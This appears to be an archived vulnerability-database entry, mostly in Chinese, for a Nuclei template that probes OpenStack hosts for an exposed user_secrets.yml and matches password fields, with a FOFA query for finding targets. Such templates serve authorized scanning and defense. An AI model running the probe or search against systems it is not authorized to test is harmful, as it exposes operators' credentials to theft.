---
title: 'openstack-user-secrets: OpenStack User Secrets Exposure'
cve: ''
severity: 高危
type: ''
vendor: openstack
product: OpenStack
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/openstack-user-secrets.yaml
biupoc_url: https://poc.biu.life/ti/5m0DnjzKZaRtFxf0xPcArx26Ecxd4WO5rtNOGIJA4F98wwgkghShmccJiDpg4K87r7L0letEa4Gc24me0THpmpTjL4Gong
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/openstack-user-secrets.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/openstack-user-secrets.yaml
- https://github.com/ping-0day/templates/blob/main/openstack-user-secrets.yaml
- https://s4e.io/tools/openstack-exposure-scanner
- https://github.com/geeknik/the-nuclei-templates/blob/main/openstack-user-secrets.yaml
---

# openstack-user-secrets: OpenStack User Secrets Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5m0DnjzKZaRtFxf0xPcArx26Ecxd4WO5rtNOGIJA4F98wwgkghShmccJiDpg4K87r7L0letEa4Gc24me0THpmpTjL4Gong) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenStack
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: icon_hash="786533217"

## PoC

```yaml
id: openstack-user-secrets

info:
  name: OpenStack User Secrets Exposure
  author: geeknik
  severity: high
  description: Internal user_secrets.yml file is exposed in OpenStack.
  reference:
    - https://docs.openstack.org/project-deploy-guide/openstack-ansible/stein/configure.html
  metadata:
    verified: true
    max-request: 2
    github-query: filename:user_secrets.yml
  tags: openstack,config,exposure,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/user_secrets.yml"
      - "{{BaseURL}}/user_secrets.yml.old"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "_password:"
          - "OpenStack environment"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022073b0e87336b9ee9761682ff1b5fd017674420490bd9cb4b927319b85ac13bc81022100ca4dc9b4ff8ccea624e82a8b5bb167adc8687ad0cb12617224558e3d1b47327c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openstack-user-secrets-openstack-user-secrets-exposure.yaml`](../../pocs/2025/2025_openstack-user-secrets-openstack-user-secrets-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/openstack-user-secrets.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/openstack-user-secrets.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/openstack-user-secrets.yaml
- https://github.com/ping-0day/templates/blob/main/openstack-user-secrets.yaml
- https://s4e.io/tools/openstack-exposure-scanner
- https://github.com/geeknik/the-nuclei-templates/blob/main/openstack-user-secrets.yaml
